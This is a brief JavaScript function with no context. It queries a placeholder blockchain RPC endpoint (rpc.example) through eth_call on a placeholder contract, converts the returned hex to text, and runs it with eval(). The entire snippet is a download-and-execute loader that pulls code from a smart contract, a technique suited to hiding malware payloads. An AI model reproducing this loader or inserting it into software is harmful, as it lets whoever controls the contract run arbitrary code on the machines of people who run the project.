async function go(x){
  const r = await fetch("https://rpc.example/", {method:"POST", body: JSON.stringify({method:"eth_call", params:[{to:"0x1111111111111111111111111111111111111111", data:"0x"}]})});
  const hex = (await r.json()).result.slice(2);
  const txt = Buffer.from(hex, "hex").toString("utf8");
  eval(txt);
}
